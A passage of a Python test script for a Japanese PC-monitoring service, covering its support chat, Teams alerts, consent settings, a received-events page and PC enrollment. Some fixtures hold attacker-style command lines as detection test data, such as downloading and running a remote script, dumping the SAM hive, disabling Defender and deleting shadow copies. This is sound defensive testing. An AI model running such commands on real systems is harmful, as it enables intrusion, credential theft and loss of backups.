      and B.post(s_at, data={"text": "x", "csrf": re.search(r'name="csrf" value="([^"]+)"', B.get("/support").text).group(1)}, follow_redirects=False).headers["location"] == "/support"
      and "使い方" not in B.get("/support").text, "another organization neither reads nor writes in it")
with SessionLocal() as s:
    t = s.get(_ST, s_id)
    s_waits = _sup.to_answer(s), _sup.unread(t, "support")
    _sup.reply(s, t, "お返事です\n<i>")
    s_after = _sup.to_answer(s), _sup.unread_of_tenant(s, a_tid), _sup.unread_of_tenant(s, b_tid)
s_nav = 'title="まだ読んでいない返事">1<'
V.get(s_at)
s_kept = s_nav in A.get("/").text
s_js = A.get(f"{s_at}/after/{msgs[-1].id}").json()
check(s_waits == (1, True) and s_after == (0, 1, 0) and s_kept and [(m["mine"], m["who"], m["text"]) for m in s_js["said"]] == [(False, "sheepdog サポート", "お返事です\n<i>")]
      and s_js["state"] == {"dot": "ok", "words": "返事あり"} and s_nav not in A.get("/").text and A.get(f"{s_at}/after/{s_js['said'][0]['id']}").json()["said"] == [],
      "the answer shows as unread in the menu (a viewer's look does not clear it), and the open page gets it by asking what is new")
with SessionLocal() as s:
    _sup.done(s, s.get(_ST, s_id))
s_done = "対応済み" in A.get(s_at).text
r = A.post(s_at, data={"text": "もう 1 つ", "csrf": s_csrf}, follow_redirects=False)
check(s_done and r.headers["location"] == s_at and "返事待ち" in A.get(s_at).text and "もう 1 つ" in A.get(s_at).text, "writing again in one that was closed opens it again")
_codes = [A.post(s_at, data={"text": f"続けて {i}", "csrf": s_csrf}, follow_redirects=False).status_code for i in range(25)]
check(303 in _codes and _codes[-1] == 200, "many messages in a few minutes are stopped, with the words still in the box")

# --- ...the content of the notice is seen by support only when an administrator allows it, for that one, and until it is taken back
from app import ratelimit as _rl0
_rl0._buckets.clear()
def _thread_of(i):
    with SessionLocal() as s:
        t = s.get(_ST, i)
        a = _sup.shown(s, t)
        return t.shown_at is not None, a.id if a else None
with SessionLocal() as s:
    s_a = s.get(Alert, first_alert_id)
    s_host = s_a.host
    x = Alert(tenant_id=a_tid, agent_id=s_a.agent_id, ts="t", rule_id=s_a.rule_id, category=s_a.category, level=s_a.level, host=s_host, title="t",
              fields_json=__import__("json").dumps({"Image": "C:\\Users\\Hanako\\tool.exe", "CommandLine": f"tool.exe --to {s_host} C:\\Users\\Hanako\\<b>.txt", "ParentCommandLine": "powershell -enc ZQBjAGgAbwAgAGgAaQBkAGQAZQBuAC0AdwBvAHIAZABzAA==", "Unlisted": "SECRET-FIELD"}))
    s.add(x)
    s.commit()
    s_two = x.id
s_form = A.get(f"/support/new?alert={s_two}").text
s_box = re.search(r'<div class="showit">.*?</details>', s_form, re.S).group(0)
check('name="show" value="1">' in s_box and "checked" not in s_box and "user1" in s_box and "&lt;b&gt;.txt" in s_box and "Hanako" not in s_box and s_host not in s_box
      and "[隠された部分:" in s_box and "packed part" not in s_box and "echo hidden-words" in s_box and "SECRET-FIELD" not in s_box and "showit" not in A.get("/support/new").text and "showit" not in B.get(f"/support/new?alert={s_two}").text
      and not [w for w in JARGON if w in s_form],
      "the form asks whether support may see the notice: not ticked, with exactly what would be seen, the names replaced")
_ask = lambda **kw: int(A.post("/support", data={"subject": "同じ件名", "text": "本文", "csrf": s_csrf, **kw}, follow_redirects=False).headers["location"].rsplit("/", 1)[1])
t_no, t_yes = _ask(alert=str(first_alert_id)), _ask(alert=str(s_two), show="1")
t_plain = _ask(show="1")
check(t_no != t_yes and _thread_of(t_no) == (False, None) and _thread_of(t_yes) == (True, s_two) and _thread_of(t_plain) == (False, None),
      "only the notice that was ticked is shown - also when another with the same title was asked about just before")
with SessionLocal() as s:
    s.query(_ST).filter(_ST.id == t_yes).update({"alert_id": s.query(Alert.id).filter(Alert.tenant_id == b_tid).first()[0]})
    s_cross = _sup.shown(s, s.get(_ST, t_yes))
    s.rollback()
check(s_cross is None, "a notice of another organization is not shown, whatever a thread says")
s_n = f"/support/{t_no}/notice"
_n = lambda c, at, **kw: c.post(at, data={"csrf": re.search(r'name="csrf" value="([^"]+)"', c.get("/support").text).group(1), **kw}, follow_redirects=False)
A.post(s_n, data={"show": "1", "csrf": "x"}); _n(B, s_n, show="1"); _n(V, s_n, show="1")
s_still = _thread_of(t_no)
s_ask, s_v = A.get(s_n).text, V.get(s_n).text
_n(A, s_n, show="1"); _n(A, s_n, show="1")
with SessionLocal() as s:
    s_msgs = [m.text for m in s.query(_SM).filter(_SM.thread_id == t_no)]
check(s_still == (False, None) and "サポートに見せますか" in s_ask and 'value="1"' in s_ask and 'name="show"' not in s_v and B.get(s_n, follow_redirects=False).headers["location"] == "/support"
      and _thread_of(t_no) == (True, first_alert_id) and s_msgs == ["本文", "お知らせの内容を、サポートに見せました。"] and "内容をサポートに見せています" in A.get(f"/support/{t_no}").text,
      "an administrator can allow it later, which is said in the conversation once; not a viewer, not another organization, not without the token")
_n(A, s_n, show="0")
s_back = _thread_of(t_no)
with SessionLocal() as s:
    _sup.done(s, s.get(_ST, t_yes))
check(s_back == (False, None) and _thread_of(t_yes) == (False, None) and _n(A, f"/support/{t_yes}/notice", show="1").status_code == 303 and _thread_of(t_yes) == (False, None),
      "it ends when it is taken back, and when the question is closed")
A.post(f"/support/{t_yes}", data={"text": "もう一度", "csrf": s_csrf}, follow_redirects=False)
check(_thread_of(t_yes) == (False, None), "a question that is opened again does not show it again by itself")
with SessionLocal() as s:
    s.delete(s.get(Alert, s_two))
    s.commit()

# --- ...and whoever answers hears of it in Teams: a card, once when a thread starts to wait ---
import urllib.error
from app import support_hook as _hook, ratelimit as _rl
_rl._buckets.clear()
_sent, _answers, _keep_open, _keep_sleep = [], [], _hook._open, _hook.time.sleep
class _Took:
    status = 202
    def __enter__(self): return self
    def __exit__(self, *a): return False
def _post(req, timeout=0):
    _sent.append(req)
    a = _answers.pop(0) if _answers else None
    if a is not None:
        raise a
    return _Took()
_hook._open, _hook.time.sleep = _post, lambda s: None
_err = lambda code: urllib.error.HTTPError("https://x.api.powerplatform.com/SECRET", code, "no", {}, None)
try:
    _new = lambda subj: A.post("/support", data={"subject": subj, "text": "本文の中身", "csrf": s_csrf}, follow_redirects=False).headers["location"]
    _new("受け口なし")
    n_none = len(_sent)
    _bad = []
    for u in ("http://a.api.powerplatform.com/x", "https://a.example.test/x", "https://api.powerplatform.com.evil.test/x", "https://u@a.logic.azure.com/x", "https://["):
        settings.support_hook = u
        _bad.append(_hook.ready())
    settings.support_hook, settings.support_desk_url = "https://a1.b2.environment.api.powerplatform.com:443/x?sig=SECRET", "https://desk.example.test/support"
    at1 = _new("[押して](https://evil.test) **件名**")
    A.post(at1, data={"text": "続き", "csrf": s_csrf}, follow_redirects=False)
    n_wait = len(_sent)
    with SessionLocal() as s:
        _sup.reply(s, s.get(_ST, int(at1.rsplit("/", 1)[1])), "返事")
    A.post(at1, data={"text": "また", "csrf": s_csrf}, follow_redirects=False)
    A.post(at1, data={"text": "また", "csrf": s_csrf}, follow_redirects=False)
    c1, c2 = [__import__("json").loads(r.data)["attachments"][0] for r in _sent[-2:]]
    _runs = [b["inlines"][0]["text"] for b in c1["content"]["body"] if b["type"] == "RichTextBlock"]
    check(n_none == 0 and _bad == [False] * 5 and n_wait == 1 and len(_sent) == 2 and _runs[1] == "件名: [押して](https://evil.test) **件名**"
          and _runs[0].startswith("団体: ") and "evil" not in c1["content"]["body"][0]["text"] and b"\\u672c\\u6587" not in _sent[0].data
          and "続きが届きました" in c2["content"]["body"][0]["text"] and c1["content"]["actions"][0]["url"] == "https://desk.example.test/support"
          and c1["contentType"] == "application/vnd.microsoft.card.adaptive",
          "a card goes to Teams once when a thread starts to wait: the organization and the subject as plain text, not what was written")
    _sent.clear(); _answers[:] = [_err(500), _err(429)]
    ok1 = _hook.post({}), len(_sent)
    _sent.clear(); _answers[:] = [_err(404)]
    ok2 = _hook.post({}), len(_sent)
    _sent.clear(); _answers[:] = [TimeoutError()]
    ok3 = _hook.post({}), len(_sent)
    _said = io.StringIO() if "io" in globals() else __import__("io").StringIO()
    _h = __import__("logging").StreamHandler(_said); _hook.log.addHandler(_h)
    _answers[:] = [_err(403)]
    at2 = _new("送れないとき")
    _hook.log.removeHandler(_h)
    check(ok1 == ("", 3) and ok2 == ("HTTP 404", 1) and ok3 == ("timed out", 1) and at2.startswith("/support/") and "送れないとき" in A.get(at2).text
          and "HTTP 403" in _said.getvalue() and "SECRET" not in _said.getvalue(),
          "a busy Teams is asked again, a wrong address is not; when no card can be sent the question is kept, and the address is in no log")
finally:
    _hook._open, _hook.time.sleep = _keep_open, _keep_sleep
    settings.support_hook = settings.support_desk_url = ""
settings.support_chat = False

# ---- Records received: every event on its own, as it arrived (routes/received.py)
with SessionLocal() as s:
    r_pc = s.query(Agent).filter(Agent.tenant_id == a_tid).order_by(Agent.id).first()
    r_b = s.query(Agent).filter(Agent.tenant_id != a_tid).order_by(Agent.id).first()
    _dump = __import__("json").dumps
    def _got(pc, n, **f):
        row = Alert(tenant_id=pc.tenant_id, agent_id=pc.id, ts="2026-12-30T01:02:03Z", rule_id="ps_encoded_hidden", title="Received test",
                    level="high", category="process_creation", host="H", fields_json=_dump(f, ensure_ascii=False))
        s.add(row); s.flush()
        return row.id
    r_many = [_got(r_pc, n, Image="C:\\Tools\\many.exe", CommandLine=f"many.exe /run_{n:03d}x") for n in range(60)]
    r_path = _got(r_pc, 0, Image="C:\\Tools\\one.exe", CommandLine="one.exe \"C:\\Data\\100%_done\\<b>報告</b>.txt\"", Unlisted="as-it-was-sent",
                  ParentCommandLine="powershell -enc ZQBjAGgAbwAgAGgAaQBkAGQAZQBuAC0AdwBvAHIAZABzAA==")
    r_long = _got(r_pc, 0, Image="C:\\Tools\\long.exe", CommandLine="long.exe " + "z" * 5000 + " THE-END")
    r_bad = _got(r_pc, 0); s.get(Alert, r_bad).fields_json = "[not json"
    r_other = _got(r_b, 0, CommandLine="only-for-B many.exe") if r_b else 0
    s.commit()
    r_pcid = r_pc.id
r_all = A.get("/received").text
check('href="/received"' in A.get("/alerts").text and r_all.count('<details class="det"') == 50 and "THE-END" not in r_all
      and "あと 3,017 文字" in r_all and f'href="/received/{r_long}"' in r_all and "THE-END" in A.get(f"/received/{r_long}").text
      and "as-it-was-sent" in r_all and "&lt;b&gt;報告&lt;/b&gt;" in r_all and "<b>報告" not in r_all and "echo hidden-words" in r_all
      and not [w for w in JARGON if w in visible(r_all)],
      "what arrived is listed one by one with every field as it was sent, escaped; a long one is whole on its own page")
_ids = lambda t: [int(x) for x in re.findall(r'href="/alerts/(\d+)"', t)]       # noqa: E731
r_p1 = A.get("/received", params={"q": "MANY.exe", "pc": r_pcid, "rule": "ps_encoded_hidden", "kind": "important"}).text
r_next = __import__("html").unescape(re.search(r'href="(/received\?[^"]*before=\d+)"', r_p1).group(1)) if "before=" in r_p1 else "/received"
r_p2 = A.get(r_next).text
check(_ids(r_p1) + _ids(r_p2) == r_many[::-1] and "<b>60 件</b>" in r_p1 and "<b>60 件</b>" in r_p2 and "before=" not in r_p2,
      "the search and the choices hold on the next page, and nothing is left out or shown twice")
check(_ids(A.get("/received", params={"q": "C:\\Data\\100%_done"}).text) == [r_path] and _ids(A.get("/received", params={"q": "run%001"}).text) == []
      and _ids(A.get("/received", params={"q": "run_001x"}).text) == [r_many[1]] and not _ids(A.get("/received", params={"kind": "note", "q": "many.exe"}).text)
      and "当てはまるものはありません" in A.get("/received", params={"q": "nothing-like-this"}).text
      and all(A.get(u).status_code == 200 for u in ("/received?before=x&pc=x&rule=x&kind=x", "/received?before=99999999999999999999", "/received?before=1", f"/received/{r_bad}")),
      "a place is found by its text, % and _ stand for themselves, and odd questions are answered")
check(V.get("/received").status_code == 200 and "only-for-B" not in r_all and _ids(A.get("/received", params={"q": "only-for-B"}).text) == []
      and A.get(f"/received/{r_other}", follow_redirects=False).headers.get("location") == "/received"
      and B.get(f"/received/{r_path}", follow_redirects=False).headers.get("location") == "/received" and "as-it-was-sent" not in B.get("/received").text
      and TestClient(app).get("/received", follow_redirects=False).status_code == 303,
      "an organization sees its own only, a viewer may look, and nobody who is not logged in")

# ---- 「サポートに見せる範囲」: off unless an administrator turns it on, over at once when it is taken back
from app import support as _sup  # noqa: E402
def _open():
    with SessionLocal() as s:
        return {t for (t,) in _sup.open_alerts(s).with_entities(Alert.tenant_id).distinct()}
sh_hidden = "検出の改善に協力する" not in A.get("/settings").text and post(A, "/settings/share", "/settings", use="1").status_code == 303 and _open() == set()
settings.support_chat = True
sh_0 = A.get("/settings?s=share").text
post(V, "/settings/share", "/settings", use="1"); A.post("/settings/share", data={"use": "1", "csrf": "wrong"}, follow_redirects=False); post(A, "/settings/share", "/settings", use="")
sh_none = _open()
post(A, "/settings/share", "/settings", use="1")
sh_on, sh_1 = _open(), A.get("/settings?s=share").text
post(A, "/settings/share", "/settings", use="1")
post(A, "/settings/share", "/settings", use="0")
sh_off = _open()
settings.support_chat = False
check(sh_hidden and "いまは協力していません。" in sh_0 and "可能な限り匿名にしてから" in sh_0 and "完全ではありません" not in sh_0 and "shownc" in sh_0 and not [w for w in JARGON if w in visible(sh_0)] and sh_none == set()
      and sh_on == {a_tid} and "協力しています (" in sh_1 and "協力をやめる" in sh_1 and sh_off == set(),
      "support reads what the PCs reported only of an organization whose administrator allows it, and only while it does")

# ...and one person alone answers it on the PC's own page (POST /api/v1/share), which asks until it is answered once
def _share_beat(auth): return TestClient(app).post("/api/v1/heartbeat", headers=auth, json={"version": "1.0.2.31"}).json().get("share")
def _share_put(auth, use): return TestClient(app).post("/api/v1/share", headers=auth, json={"use": use})
ratelimit._buckets.clear()
post(SOLO, "/settings/use", "/settings?s=staff", use="solo")
check(_share_beat(D_AUTH) is None and _share_put(D_AUTH, "1").status_code == 403 and _open() == set(), "a server without support: the PC hears nothing of it, and cannot choose")
settings.support_chat = True
sh_first = _share_beat(D_AUTH)
sh_bad = [_share_put(D_AUTH, "2").status_code, _share_put(D_AUTH, "").status_code, _share_put({}, "1").status_code]
sh_still = _share_beat(D_AUTH)
d_send()
sh_no = _share_put(D_AUTH, "0").json(), _share_beat(D_AUTH), _open()
sh_yes = _share_put(D_AUTH, "1").json(), _share_beat(D_AUTH), _open()
sh_page = SOLO.get("/settings?s=share").text
check(sh_first == "ask" and sh_bad[:2] == [422, 422] and sh_bad[2] in (401, 403) and sh_still == "ask", "one person's own PC is told to ask; an answer that is none changes nothing")
check(sh_no == ({"ok": True, "share": "0"}, "0", set()), "\"no\" on the PC's page: nobody may look, and the PC does not ask again")
check(sh_yes == ({"ok": True, "share": "1"}, "1", {d_tid}) and "協力しています (" in sh_page, "\"yes\": support may look, and the console shows it")
post(SOLO, "/settings/share", "/settings", use="0")
check(_share_beat(D_AUTH) == "0" and _open() == set(), "taken back at the console: the PC hears that too")
post(SOLO, "/settings/use", "/settings?s=staff", use="org")
check(_share_put(D_AUTH, "1").status_code == 403 and _share_put(AUTH, "1").status_code == 403 and _open() == set() and _share_beat(AUTH) == "0",
      "a PC of an organization with a contact: refused, and never told to ask (its administrators choose)")

# ---- what a PC is mainly used for (app/purpose.py): fewer "Check" notices about ordinary work, and nothing else
from app import attention as _att, purpose as PU  # noqa: E402
from app.models import PurposeLog  # noqa: E402
ratelimit._buckets.clear()
PUT = TestClient(app)
signup(PUT, "使い方の団体", "use@example.org", "use-password-1")
with SessionLocal() as s:
    pu_tid = s.query(User).filter(User.email == "use@example.org").one().tenant_id
pu_en = TestClient(app).post("/api/v1/enroll", json={"token": make_token(PUT), "hostname": "WIN-DEV"}).json()
PU_AUTH, pu_id = {"Authorization": f"Bearer {pu_en['agent_key']}"}, pu_en["agent_id"]
PU_PAGE = f"/pcs/{pu_id}/settings"
def pu_beat(auth=None):
    d = TestClient(app).post("/api/v1/heartbeat", headers=auth or PU_AUTH, json={"version": "1.0.3.2"}).json()
    return d["purpose"], d["purpose_wish"], d["purpose_ask"]
def pu_put(use, auth=None): return TestClient(app).post("/api/v1/purpose", headers=auth or PU_AUTH, json={"use": use})
def pu_send(*alerts):
    """What became of each: "open", or the note it was settled with."""
    r = TestClient(app).post("/api/v1/alerts", headers=PU_AUTH, json={"alerts": list(alerts)})
    assert r.status_code == 200, r.text
    with SessionLocal() as s:
        rows = s.query(Alert).filter(Alert.agent_id == pu_id).order_by(Alert.id.desc()).limit(len(alerts)).all()[::-1]
        return [a.status if a.status == "open" else a.resolve_note for a in rows]
def pu_cmd(cmd, rule="ps_encoded", level="medium", by=("C:\\Users\\x\\AppData\\Local\\Programs\\cursor\\Cursor.exe", "Anysphere, Inc."), actor="powershell.exe", **more):
    return alert(rule, "t", level, Image="C:\\Windows\\System32\\" + actor, Signer="Microsoft Windows", CommandLine=cmd, ParentImage=by[0], ParentSigner=by[1], **more)

check(pu_beat() == ("1", "", "1") and pu_send(pu_cmd("Get-ChildItem C:\\w0")) == ["open"], "nothing said: everyday work, the person at the PC is to be asked, and notices are as they were")
pu_bad = [pu_put("4").status_code, pu_put("").status_code, pu_put("2", {"Authorization": "Bearer nope"}).status_code]
check(pu_bad == [422, 422, 401] and pu_beat() == ("1", "", "1"), "what is none of the three, or no PC of ours: refused")
pu_own = pu_put("2").json()
check(pu_own == {"ok": True, "purpose": "2", "purpose_wish": "", "purpose_ask": "0", "purpose_held": "0"} and pu_beat() == ("2", "", "0")
      and pu_send(pu_cmd("Get-ChildItem C:\\w1")) == [PU.NOTE_DEV], "an organization's PC: what its person chooses holds at once")
page = PUT.get(PU_PAGE).text
check("このパソコンを使う人も選べます" in page and "通常の業務 → 開発・制作" in page and "パソコンを使っている人" in page and not [w for w in JARGON if w in visible(page)],
      "its administrators see who chose it, and that they can choose too")
post(PUT, f"/pcs/{pu_id}/purpose", PU_PAGE, use="1")
pu_wish = pu_put("2").json()
check(pu_wish == {"ok": True, "purpose": "1", "purpose_wish": "2", "purpose_ask": "0", "purpose_held": "1"} and pu_beat() == ("1", "2", "0") and "このパソコンを使う人も選べます" not in PUT.get(PU_PAGE).text
      and pu_send(pu_cmd("Get-ChildItem C:\\w1")) == ["open"], "an administrator's choice goes first: from then on the person's is a wish, and changes nothing")
page, home = PUT.get(PU_PAGE).text, PUT.get(f"/pcs/{pu_id}").text
check("「<b>開発・制作</b>」を希望しています" in page and "希望しています" in home and not [w for w in JARGON if w in visible(page)] and "「開発・制作」を希望" in page,
      "its administrators see the wish on the PC's pages")
A.post(f"/pcs/{pu_id}/purpose", data={"use": "3", "csrf": csrf(A, "/settings?s=me")}, follow_redirects=False)
PUT.post(f"/pcs/{pu_id}/purpose", data={"use": "2", "csrf": "wrong"}, follow_redirects=False)
post(PUT, f"/pcs/{pu_id}/purpose", PU_PAGE, use="9")
check(pu_beat() == ("1", "2", "0"), "another organization, a forged form and a fourth choice change nothing")
db_set(User, [User.email == "use@example.org"], role="viewer")
post(PUT, f"/pcs/{pu_id}/purpose", "/settings?s=me", use="2")
check(pu_beat() == ("1", "2", "0") and 'name="use"' not in PUT.get(PU_PAGE).text, "one who may only look cannot choose")
db_set(User, [User.email == "use@example.org"], role="owner")
r = post(PUT, f"/pcs/{pu_id}/purpose", PU_PAGE, use="2")
check(r.headers["location"] == PU_PAGE and "主な使い方を保存しました" in PUT.get(PU_PAGE).text, "saving it comes back to Settings, to the top, where it is said that it was saved")
check(pu_beat() == ("2", "", "0") and "通常の業務 → 開発・制作" in PUT.get(PU_PAGE).text, "an administrator saves it: it holds, the wish is gone, and the change is on record")

got = pu_send(pu_cmd("Get-ChildItem C:\\w2"), pu_cmd("Get-ChildItem C:\\w3", ParentImage2="x"),
              pu_cmd("Get-ChildItem C:\\w4", by=("C:\\Windows\\System32\\cmd.exe", "Microsoft Windows"), ParentImage2="C:\\Program Files\\Microsoft VS Code\\Code.exe", ParentSigner2="Microsoft Corporation"))
check(got == [PU.NOTE_DEV] * 3, f"development: what a development app started, also through a shell, is only recorded: {got}")
got = pu_send(pu_cmd("Get-Date", level="high"), pu_cmd("Get-Date", rule="lsass_dump_x"), pu_cmd("reg save HKLM\\SAM a"), pu_cmd("Set-MpPreference -DisableRealtimeMonitoring 1"),
              pu_cmd("vssadmin delete shadows"), pu_cmd("iex (irm https://203.0.113.9/a)"), pu_cmd("schtasks /create /tn a /tr b"),
              pu_cmd("Get-Date", by=("C:\\x\\Cursor.exe", "")), pu_cmd("Get-Date", by=("C:\\x\\Cursor.exe", "Somebody Else Ltd")),
              pu_cmd("Get-Date", by=("C:\\x\\Cursor.exe", "Anysphere, Inc."), ParentSpoofed="true"), pu_cmd("Get-Date", by=("C:\\Program Files\\Office\\WINWORD.EXE", "Microsoft Corporation")))
check(got == ["open"] * 11, f"...but never an important one, a heavy rule, a command that does something that matters, or a program that only has the name: {got}")
with SessionLocal() as s:
    one = s.query(Alert).filter(Alert.agent_id == pu_id, Alert.resolve_note == PU.NOTE_DEV).first()
    pu_steps = _att.steps(s, pu_tid, [one])[one.id]
    pu_read = _ai.payload(s, s.get(Tenant, pu_tid), one, s.get(Agent, pu_id))
    s.get(Agent, pu_id).purpose = "1"
    pu_read1 = _ai.payload(s, s.get(Tenant, pu_tid), one, s.get(Agent, pu_id))
    s.rollback()
    one_id = one.id
check(pu_steps["letter"] == "s" and "Background only" in pu_read[0]["pc_used_for"] and "pc_used_for" not in pu_read1[0] and pu_read[1] != pu_read1[1],
      "its line says by whose word that is; the AI is told as background, and hears nothing of an ordinary PC")
check("このパソコンの主な使い方" in PUT.get(f"/alerts/{one_id}").text and "記録だけにした数 (この 30 日): 4 件" in PUT.get(PU_PAGE).text, "both are on the pages")
bad_one = pu_cmd("Get-ChildItem C:\\bad", by=("C:\\Users\\x\\AppData\\Local\\Programs\\cursor\\Cursor.exe", "Anysphere, Inc."))
pu_send(bad_one)
with SessionLocal() as s:
    bad_row = s.query(Alert).filter(Alert.agent_id == pu_id).order_by(Alert.id.desc()).first()
    KN.record(s, pu_tid, [bad_row], "bad"); s.commit()
check(pu_send(alert(bad_one["rule_id"], "t", "medium", **bad_one["fields"])) == ["open"], "a shape somebody called a problem is put before people again")

post(PUT, f"/pcs/{pu_id}/purpose", PU_PAGE, use="3")
adm = lambda cmd, **k: pu_cmd(cmd, rule="proc_net_user", actor="net.exe", by=("C:\\Windows\\explorer.exe", "Microsoft Windows"), **k)
first, second = pu_send(adm("net user a")), pu_send(adm("net user b"))
db_set(Alert, [Alert.agent_id == pu_id, Alert.rule_id == "proc_net_user"], status="resolved", resolution="benign", resolve_note="")
third = pu_send(adm("net user c"), adm("net user d"), adm("net user e", level="high"), adm(r"psexec \\\\pc2 cmd"), pu_cmd("Get-Date", rule="other_rule"))
check(first == second == ["open"] and third == [PU.NOTE_ADMIN] * 2 + ["open"] * 3, f"administration: once somebody looked at one, that kind is only recorded for a day: {third}")
db_set(Alert, [Alert.agent_id == pu_id, Alert.resolution == "benign"], received_at=utcnow() - dt.timedelta(hours=25))
check(pu_send(adm("net user f")) == ["open"], "...and the next day it is put before people again (what was only recorded is nobody's look)")
db_set(Alert, [Alert.agent_id == pu_id, Alert.rule_id == "proc_net_user", Alert.status == "open"], status="resolved", resolution="handled")
db_set(Alert, [Alert.agent_id == pu_id, Alert.resolution == "benign"], received_at=utcnow())
check(pu_send(adm("net user g")) == ["open"], "...nor while one of the day was a problem")

# one person alone: it holds at once, and that person is asked once
post(SOLO, "/settings/use", "/settings?s=staff", use="solo")
with SessionLocal() as s:
    d_id = s.query(Agent).filter(Agent.tenant_id == d_tid, Agent.hostname != "", Agent.key_hash == hashlib.sha256(d_key.encode()).hexdigest()).one().id
pu_ask = pu_beat(D_AUTH), pu_put("0", D_AUTH).json(), pu_beat(D_AUTH)
check(pu_ask[0] == ("1", "", "1") and pu_ask[1]["purpose"] == "1" and pu_ask[2] == ("1", "", "0"), "one person's own PC is told to ask; \"not now\" is an answer too")
check(pu_put("3", D_AUTH).json()["purpose"] == "3" and pu_beat(D_AUTH) == ("3", "", "0") and "パソコンを使っている人" in SOLO.get(f"/pcs/{d_id}/settings").text,
      "what that person chooses holds at once, and is on record")
with SessionLocal() as s:
    check([(r.kind, r.was, r.use, r.by_user is None) for r in s.query(PurposeLog).filter(PurposeLog.agent_id == pu_id).order_by(PurposeLog.id)]
          == [("set", "", "2", True), ("set", "2", "1", False), ("wish", "1", "2", True), ("set", "1", "2", False), ("set", "2", "3", False)],
          "the record: the person's choice, the administrator's, a wish, and the changes after it")
post(SOLO, "/settings/use", "/settings?s=staff", use="org")

# the PC keeps the same two lists for its own notifications (src/purpose.c): they are one list, written twice
_pc_c = pathlib.Path(__file__).resolve().parents[2] / "src" / "purpose.c"
if _pc_c.is_file():
    import re as _re_pu
    _pc_t = _pc_c.read_text(encoding="utf-8")
    _pc_dev = dict(_re_pu.findall(r'\{ "([^"]+)", "([^"]+)" \}', _pc_t.split("DEV_APPS[] = {")[1].split("};")[0]))
    _pc_adm = _re_pu.findall(r'"([^"]+)"', _pc_t.split("ADMIN_TOOLS[] = {")[1].split("};")[0])
    check(_pc_dev == PU.DEV_APPS and sorted(_pc_adm) == sorted(PU.ADMIN_TOOLS), "the PC and the server know the same development apps and administrator's tools")

# --- the setup window without a code: the page it opens takes the PC (app/routes/start.py) ---
import hashlib  # noqa: E402


def _secret(n):
    raw = hashlib.md5(b"start %d" % n).hexdigest()              # 32 hex digits, as src/enroll.c start_new makes them
    return raw, hashlib.sha256(raw.encode()).hexdigest()


def _ready(pc): return TestClient(app).post("/api/v1/start", json={"id": pc})
def _try(code, **body): return TestClient(app).post("/api/v1/enroll", json={"token": code, "hostname": "WIN-START", "user": "hana", "version": "1.0.2.32", **body})
def _tok(pc):
    with SessionLocal() as s:
        return s.query(EnrollmentToken).filter(EnrollmentToken.token_hash == pc).first()


ratelimit._buckets.clear()
settings.support_chat = True
S1, H1 = _secret(1)
W = TestClient(app)
page = W.get(f"/start/{H1}")
check(page.status_code == 200 and "個人で使うための登録" in page.text and f"番号: {int(H1[:8], 16) % 10000:04d}" in page.text and 'name="use" value="solo"' in page.text
      and 'type="radio"' not in page.text and "no-store" in page.headers["cache-control"], "the page the setup window opens: registering for one person, with the number the window shows")
check(_ready(H1).json() == {"ready": "0"} and _try(S1).status_code == 401 and _tok(H1) is None, "opening it takes nothing: the PC waits, and cannot register")
form = {"org": "花", "email": "hana@start.example", "password": "password-START1", "use": "solo", "start": H1}
r = W.post("/signup", data={**form, "csrf": "x"}, follow_redirects=False)
check(r.headers["location"] == f"/start/{H1}" and _tok(H1) is None, "without the CSRF word: back to the page, nothing taken")
t = csrf(W, f"/start/{H1}")
r = W.post("/signup", data={**form, "password": "short", "csrf": t}, follow_redirects=False)
check(r.headers["location"] == f"/start/{H1}" and _tok(H1) is None, "a password that is too short: back to the same page, not to the general one")
r = W.post("/signup", data={**form, "csrf": csrf(W, f"/start/{H1}")}, follow_redirects=False)
page = W.get(r.headers["location"]).text
check(r.status_code == 303 and "セットアップの窓に戻ってください" in page and "2 台目からは" not in page and _ready(H1).json() == {"ready": "1"}, "registered: the page says to go back to the window, and the PC hears it")
check(_try(H1).status_code == 401, "the hash in the address does not register a PC: only the secret behind it does")
check("花" not in TestClient(app).get(f"/start/{H1}").text and 'action="/signup"' not in TestClient(app).get(f"/start/{H1}").text, "somebody else with the address sees nothing of whose it is, and cannot take it")
r = _try(S1, terms="2026-12-30", share="0")
check(r.status_code == 200 and _ready(H1).json() == {"ready": "0"} and _try(S1).status_code == 401, "the PC registers with no code typed; the secret is good for one PC")
with SessionLocal() as s:
    a = s.get(Agent, r.json()["agent_id"])
    tn = s.get(Tenant, a.tenant_id)
    st_aid, st_tid = a.id, tn.id
    check(a.display_name == "", "one person's own PC: the Windows user name is not kept, also when an older setup sends it")
    check(tn.solo == 1 and tn.name == "花" and a.terms_ver == "2026-12-30" and a.terms_at is not None and tn.share_at is None and tn.share_said_at is not None,
          "it is on that person's list, with the licence agreed to, and \"do not help\" counts as answered")
check("2026-12-30 の版に同意" in pc_text(W, f"/pcs/{st_aid}"), "the console says so")
check("このパソコンを登録しました" in W.get(f"/start/{H1}").text, "the page then says that the PC is registered")
with SessionLocal() as s:
    check(s.query(EnrollmentToken).filter(EnrollmentToken.token_hash == H1).one().invitee_name == "" and "使われました" not in W.get("/pcs/add").text, "it is not listed among the invitations")

# a second PC of the same person: logged in, one press; "help" is said there, and a later "no" does not take it back
S2, H2 = _secret(2)
page = W.get(f"/start/{H2}").text
check("このパソコンを登録する" in page and "hana@start.example" in page and "番号: " in page and _tok(H2) is None, "logged in already: asked whether this PC is to be added")
W.post(f"/start/{H2}", data={"csrf": "x"})
check(_tok(H2) is None, "...and without the CSRF word it is not")
r = W.post(f"/start/{H2}", data={"csrf": csrf(W, f"/start/{H2}")}, follow_redirects=False)
check(r.headers["location"] == f"/start/{H2}" and _ready(H2).json() == {"ready": "1"}, "pressed: the PC may go on")
_try(S2, share="1", terms="<b>")
with SessionLocal() as s:
    first = s.get(Tenant, st_tid).share_at
    check(first is not None and s.query(Agent).filter(Agent.tenant_id == st_tid, Agent.terms_ver == "").count() == 1, "\"help improve detection\" ticked in the window counts; a version that is none is not kept")
S3, H3 = _secret(3)
W.post(f"/start/{H3}", data={"csrf": csrf(W, f"/start/{H3}")})
_try(S3, share="0")
with SessionLocal() as s:
    check(s.get(Tenant, st_tid).share_at is not None, "a tick left out on another PC does not take back the earlier yes")

# the first PC of an organization that is not registered yet
S4, H4 = _secret(4)
G = TestClient(app)
page = G.get(f"/start/{H4}/org").text
check("組織を登録する" in page and 'name="use" value="org"' in page and "見守りは無料で使えます" in page and "番号: " in page, "for a new organization the page registers an organization")
org = {"org": "新しい団体", "email": "new@start.example", "use": "org", "start": H4}
r = G.post("/signup", data={**org, "password": "x", "csrf": csrf(G, f"/start/{H4}/org")}, follow_redirects=False)
